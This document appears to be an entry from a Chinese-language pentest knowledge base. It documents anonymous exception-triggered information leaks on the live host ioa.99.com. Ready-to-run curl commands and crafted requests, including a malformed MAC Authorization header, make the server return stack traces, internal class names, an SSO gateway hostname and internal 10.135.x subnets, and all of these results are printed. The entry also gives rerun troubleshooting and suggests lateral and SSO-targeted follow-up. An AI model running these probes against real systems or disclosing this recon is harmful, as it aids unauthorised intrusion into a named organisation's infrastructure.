# ioa.99.com ASP.NET WebAPI 未处理异常信息泄露（Autofac IoC / MAC 鉴权过滤器）

## 0. 前置条件
- 目标：`https://ioa.99.com`（CNAME `ga-*.aliyunga0019.com`，A 记录 `47.57.238.151` / `47.57.69.86`，阿里云 GA；测试时未见 WAF）。
- 无需任何认证：无 Cookie、无 Authorization（触发器 B 的 Authorization 是我们自己构造的畸形值，不是有效凭据）。
- 指纹：响应头 `X-Powered-By: ASP.NET`；路由形态 `/api/{controller}/{action}`；根路径为自研 UC-SDK 登录页。
- 直连 vs 代理：实测执行机直连 `47.57.238.151:443` 可达；代理链路故障时会出现 502/空包，务必用同 host 根路径做对照，避免把出口问题当成目标加固。

## 1. 触发器 A：Autofac 控制器未注册异常（回吐程序集与 IoC 结构）

```http
GET /api/Upload/ZZQNoSuchAction28673 HTTP/2
Host: ioa.99.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36
Accept: */*
```

实测响应（HTTP/2 500，`application/json`，1038B）：

```json
{"Message":"出现错误。",
 "ExceptionMessage":"The requested service 'Nd.Erp.Mobile.Service.Upload.UploadController' has not been registered. ...",
 "ExceptionType":"Autofac.Core.Registration.ComponentNotRegisteredException",
 "StackTrace":"... 在 Nd.Hr.Webs.AutofacContainer.<>c__DisplayClass9_0.<CreateContainer>b__51(...)
               在 Nd.Hr.Webs.Ioc.AutofacApiControllerActivator.Create(...) ..."}
```

泄露物：
| 内容 | 意义 |
|---|---|
| `Nd.Erp.Mobile.Service.Upload.UploadController` | 内部 ERP 移动端程序集与控制器全名，证明该 Controller 类型已编译进站点 |
| `Autofac.Core.Registration.ComponentNotRegisteredException` | 明确使用了 Autofac 作为 IoC 容器 |
| `Nd.Hr.Webs.AutofacContainer` / `Nd.Hr.Webs.Ioc.AutofacApiControllerActivator` | 自研 IoC 装配与 WebAPI 控制器激活器类名，可推断内部分层与命名规范 |

利用边界：异常发生在**动作选择之前**（控制器激活阶段），因此即便知道 `UploadController` 存在，也无法借这个异常调用它的任何 action；它只是坐标，不是入口。

## 2. 触发器 B：MAC 鉴权过滤器畸形头 → 500 回吐完整调用栈 + 整包请求头

```http
GET /api/BaseSet/GetServerTimeS HTTP/2
Host: ioa.99.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36
Authorization: MAC id="1",nonce="uc-valid-10.135.1.161^1788341424919^26916066"
```

实测响应（HTTP/2 500，`text/plain`，2380B，节选）：

```text
datetime:2026/11/12 2:40:48 ActionContext:System.Web.Http.Controllers.HttpActionContext,
Exception:给定关键字不在字典中。,
ExceptionStack 在 Nd.Hr.Domain.Common.MacTokenAttribute.VerifyMacToken(String value, Uri uri, Dictionary`2 sdpHeader, String method)
              在 Nd.Hr.Domain.Common.MacTokenAttribute.HttpPostMethodForUc(...)
              在 Nd.Hr.Domain.Common.MacTokenAttribute.OnAuthorization(...)
...
Headers: { X-Real-IP: 47.97.242.119, X-Forwarded-For: <client>,..., GA-AP: cn-hongkong, EagleEye-TraceId: ... }
```

要点：
1. 根因是鉴权过滤器用字典直接索引（`给定关键字不在字典中。`），对畸形 MAC 头没有 `TryGetValue` / 字段数校验；
2. `nonce` 采用目标侧真实格式 `uc-valid-<内网IP>^<毫秒时间戳>^<序号>` 更容易踩中解析分支；
3. 500 时 ASP.NET 把**整个请求头集合**回显给匿名请求者 —— 其中 `X-Real-IP` 是网关改写后的真实客户端地址，`GA-AP` 暴露 GA 接入点（cn-hongkong），说明客户端伪造的 XFF 与网关注入值可被区分。

泄露物：`MacTokenAttribute.VerifyMacToken/HttpPostMethodForUc/OnAuthorization` 的类名与完整方法签名（含参数类型 `Dictionary\`2`），以及命名空间 `Nd.Hr.Domain.Common` —— 足以还原鉴权模型的调用链与签名算法入口。

## 3. 基线：常规错误响应也带内网坐标

```http
GET /api/BaseSet/GetServerTimeS HTTP/2
Host: ioa.99.com
```

```json
{"host_id":"uc-gateway.sdp.cn.<内部域>",
 "request_id":"uc-valid-10.135.1.161^1788341424919^26916472",
 "server_time":"2026-11-12T02:40:38.147+08:00",
 "code":"UC/INVALID_NONCE","message":"Nonce串无效","http_code":"401"}
```

- `host_id` 暴露 SSO 网关主机名 `uc-gateway.<内部域>`；
- `request_id` 由服务端生成，其中嵌入的内网地址在多次请求间于 `10.135.1.61` / `10.135.1.161` / `10.135.2.75` / `10.135.2.143` 轮换 → 可据此判断后端为多实例、存在 10.135.1.x 与 10.135.2.x 两个网段。

## 4. 复现步骤（可直接照抄）

```bash
B=https://ioa.99.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36'

# 0) 指纹与可达性对照
curl -sk -D- -o /dev/null "$B/" -A "$UA"

# 1) 触发器 A
curl -sk -D- "$B/api/Upload/ZZQNoSuchAction28673" -A "$UA"

# 2) 触发器 B
curl -sk -D- "$B/api/BaseSet/GetServerTimeS" -A "$UA" \
  -H 'Authorization: MAC id="1",nonce="uc-valid-10.135.1.161^1788341424919^26916066"'

# 3) 基线（看 host_id / request_id）
curl -sk "$B/api/BaseSet/GetServerTimeS" -A "$UA"
```

## 5. 判据

成立需同时满足：
- a) 触发器 A：`500` + `application/json` + 响应体含 `ComponentNotRegisteredException` 与 `AutofacApiControllerActivator`；
- b) 触发器 B：`500` + `text/plain` + 响应体含 `MacTokenAttribute.VerifyMacToken` 且末尾有 `Headers: {` 段；
- c) 基线：`400` + `host_id` + `request_id` 中带 `10.x` 内网地址（证明内网坐标来自目标侧）。

只有 a 也能确认 IoC/程序集泄露；只有 c 只能算常规错误响应信息泄露，强度弱。

## 6. 失败排查

| 现象 | 可能原因 |
|---|---|
| 404「找不到与请求 URI 匹配的 HTTP 资源」 | 不是同一产品/不是 `/api` 前缀；先用根路径或前端 JS 里的 `baseset` 关键字确认路由 |
| 403 / 502 / 0 字节 | 出口代理或前置节点问题；用同 host 根路径与 `example.com` 做对照，换出口或直连 |
| 触发器 A 回 200/404 而非 500 | 目标版本已注册该控制器，或已加全局异常处理器 → 该点已修复 |
| 触发器 B 回 401 JSON 而非 500 | 过滤器已加 try/catch 包装，泄露面收窄；此时仍可看 `host_id`/`request_id` |
| 500 但 body 为 HTML 黄屏 | 站点改了 `customErrors`/`IncludeErrorDetailPolicy`，JSON API 走的是自研异常管道，需重新找触发点 |

## 7. 危害边界（实测结论）

- 已达成：匿名获得内部程序集/类名、自研 IoC 装配结构与控制器激活器实现线索、MAC 鉴权过滤器的类名+方法签名+调用栈、SSO 网关主机名、后端内网网段与多实例布局。
- **未**取得：任何凭据、MAC token、会话、业务数据；触发 B 回显的只是本次请求自身的头。
- 延伸方向（非本条已验证范围）：按泄露的签名方法名定位 MAC 算法实现、以 `10.135.x` 与 `uc-gateway` 为坐标做横向/SSO 定向验证。不要在本条目下宣称已取权。

## 8. 与同主机其他条目的关系

- kb id=663：同主机 `GET /api/baseset/GetServerConfig` 的 **200 配置回吐** + 404 控制器/动作存在性 oracle —— 触发面、泄露物完全不同，勿混为一条。
- 本条：**500 未处理异常** 回吐（Autofac IoC + 鉴权过滤器栈 + 整包请求头）。
